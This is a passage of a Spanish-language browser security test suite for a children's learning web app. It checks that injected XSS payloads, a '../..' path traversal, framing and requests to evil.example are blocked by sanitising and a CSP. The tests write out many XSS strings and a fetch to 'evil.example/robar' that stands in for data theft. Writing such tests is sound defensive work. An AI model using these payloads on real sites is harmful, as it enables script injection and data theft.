      const { ctx, peticiones, errores } = await contexto({ sinCSP: true });
      const indice = JSON.parse(fs.readFileSync(path.join(RAIZ, 'contenido/indice.json'), 'utf8'));
      indice.cursos['5'] = '5º<img src=x onerror="window.__xss=\'curso\'">';
      indice.asignaturas[0].emoji = '<img src=x onerror="window.__xss=\'emoji\'">';
      indice.asignaturas[0].color = 'red;background:url(https://evil.example/c.png)';
      indice.temas[0].emoji = '<svg onload="window.__xss=\'temaemoji\'">';
      indice.temas[0].titulo = '<img src=x onerror="window.__xss=\'titulo\'">';
      indice.temas.push({ id: 'malo"><img src=x onerror=window.__xss=1>', curso: 5, asignatura: 'matematicas', titulo: 't', emoji: 'x', archivo: '../../habitos/index.md' });
      await ctx.route(u => u.href.startsWith(URL_APP + 'contenido/indice.json'), r => r.fulfill({ contentType: 'application/json', body: JSON.stringify(indice) }));
      const archivo0 = indice.temas[0].archivo;
      await ctx.route(u => u.href.startsWith(URL_APP + 'contenido/' + archivo0), r => r.fulfill({ contentType: 'text/markdown', body:
        '## Título <img src=x onerror="window.__xss=\'h2\'">\n\nTexto **<script>window.__xss="p"</script>** y [enlace](javascript:window.__xss=1)\n\n' +
        '![a](https://evil.example/rastreo.png)\n\n![b](//evil.example/r2.png)\n\n![c](javascript:alert(1))\n\n![d" onerror="window.__xss=\'img\'](img/icono.svg)\n\n' +
        '| a <img src=x onerror=window.__xss=1> | b |\n|---|---|\n| <svg onload=window.__xss=1> | c |\n\n> <img src=x onerror=window.__xss=1>\n\n' +
        '# Examen\n? Pregunta <img src=x onerror="window.__xss=\'q\'">\n+ <img src=x onerror="window.__xss=\'op\'">\n- otra\n> <svg onload="window.__xss=\'exp\'">\n' }));
      const page = await ctx.newPage();
      await page.goto(URL_APP);
      await page.click('.perfil[data-id="nino"] .perfil__nombre');
      await page.waitForSelector('.asignatura');
      await page.goto(URL_APP + '#/asignatura/5/matematicas'); await page.waitForTimeout(200);
      await page.goto(URL_APP + '#/tema/' + indice.temas[0].id); await page.waitForSelector('.apuntes');
      await page.click('.botones [data-accion="empezar-examen"]'); await page.waitForSelector('.pregunta');
      await page.click('[data-accion="responder"]'); await page.waitForTimeout(300);
      const e = await estado(page);
      ok(!e.xss, 'Un índice o un tema con código no lo ejecuta', e.xss);
      const imgsFuera = peticiones.filter(p => /evil\.example/.test(p.url)).map(p => p.url);
      ok(!imgsFuera.length, 'Las imágenes de otras webs en los apuntes no se cargan', imgsFuera.join(' | '));
      ok(!peticiones.some(p => p.url.includes('habitos')), 'Una ruta de archivo con «..» no sale de la carpeta de la app');
      ok(!errores.length, 'Sin errores de JavaScript con contenido manipulado', errores.join(' | '));
      await ctx.close();
    });

    /* ---------- La CSP bloquea el código inyectado ---------- */
    titulo('La política de seguridad (CSP) frena el código aunque se colara');
    await escenario(async () => {
      const { ctx, peticiones } = await contexto();
      const page = await ctx.newPage();
      await page.goto(URL_APP);
      await page.waitForSelector('.perfil');
      const r = await page.evaluate(async () => {
        const d = document.createElement('div');
        d.innerHTML = '<img src="x" onerror="window.__xss=\'inline\'">';
        document.body.appendChild(d);
        const s = document.createElement('script'); s.textContent = 'window.__xss="script"'; document.body.appendChild(s);
        setTimeout('window.__xss="eval"', 0); // código en texto: equivale a eval
        let fetchBloqueado = false; try { await fetch('https://evil.example/robar?t=1'); } catch (e) { fetchBloqueado = true; }
        const ext = document.createElement('script'); ext.src = 'https://evil.example/x.js'; document.body.appendChild(ext);
        await new Promise(res => setTimeout(res, 400));
        return { xss: window.__xss, fetchBloqueado, violaciones: window.__violaciones };
      });
      ok(!r.xss, 'Los atributos on…= y los <script> inyectados no se ejecutan', r.xss);
      ok(r.violaciones.some(v => v === 'script-src ← eval'), 'eval y el código en texto están bloqueados', r.violaciones.join(' | '));
      ok(r.fetchBloqueado && r.violaciones.some(v => v.startsWith('connect-src')), 'Enviar datos a otra web (fetch) está bloqueado', r.violaciones.join(' | '));
      ok(r.violaciones.some(v => v.startsWith('script-src')), 'Cargar scripts de otra web está bloqueado', r.violaciones.join(' | '));
      const salen = peticiones.filter(p => /evil\.example/.test(p.url) && p.fallo !== 'csp').map(p => p.url + ' ' + p.fallo);
      ok(!salen.length, 'La CSP corta todas las peticiones hacia la web ajena antes de que salgan', salen.join(' | '));
      await ctx.close();
    });

    /* ---------- Abrir la app dentro de otra web ---------- */
    titulo('Ataque: abrir la app dentro de otra web (iframe)');
    await escenario(async () => {
      const { ctx, errores } = await contexto();
      const page = await ctx.newPage();
      await page.goto(URL_OTRA);
      await page.waitForTimeout(1500);
      const marco = page.frames().find(f => f.url().startsWith(URL_APP));
      if (!marco) ok(page.url().startsWith(URL_APP), 'La app sale del marco y se abre a pantalla completa', page.url());
      else {
        const r = await marco.evaluate(() => ({ marcada: document.documentElement.hasAttribute('data-enmarcada'),
          visible: getComputedStyle(document.documentElement).display !== 'none', perfiles: document.querySelectorAll('.perfil').length }));
        ok(r.marcada && !r.visible && r.perfiles === 0, 'Dentro de otra web la app se oculta y no arranca', JSON.stringify(r));
      }
      ok(!errores.length, 'Sin errores de JavaScript al enmarcarla', errores.join(' | '));
      await ctx.close();
    });

    /* ---------- El detector funciona ---------- */
    titulo('Autocomprobación: el detector caza un acceso indebido');
    await escenario(async () => {
      const { ctx } = await contexto();
      const page = await ctx.newPage();
      await page.goto(URL_APP);
      await page.waitForSelector('.perfil');
      const r = await page.evaluate(() => { localStorage.getItem('habitos_v1_hab'); localStorage['vacaciones_v1_clave']; Object.keys(localStorage); return window.__accesos; });
      ok(r.length >= 3 && r.some(x => x.includes('habitos_v1_hab')) && r.some(x => x.includes('vacaciones_v1_clave')) && r.some(x => x.includes('enumerar')),
        'El espía detecta lecturas del token de Habitica, de la contraseña de Vacaciones y de la lista de claves', r.join(' | '));
      await ctx.close();
    });
  } finally {
    await navegador.close();
    srvApp.close(); srvOtra.close();
  }

  console.log('\n' + (fallos ? '❌ ' + fallos + ' comprobación(es) fallida(s).' : '✅ Todas las comprobaciones de seguridad y de uso normal han pasado.'));
  process.exit(fallos ? 1 : 0);
}

main().catch(e => { console.error('\n❌ Error inesperado en la prueba:', e); process.exit(1); });
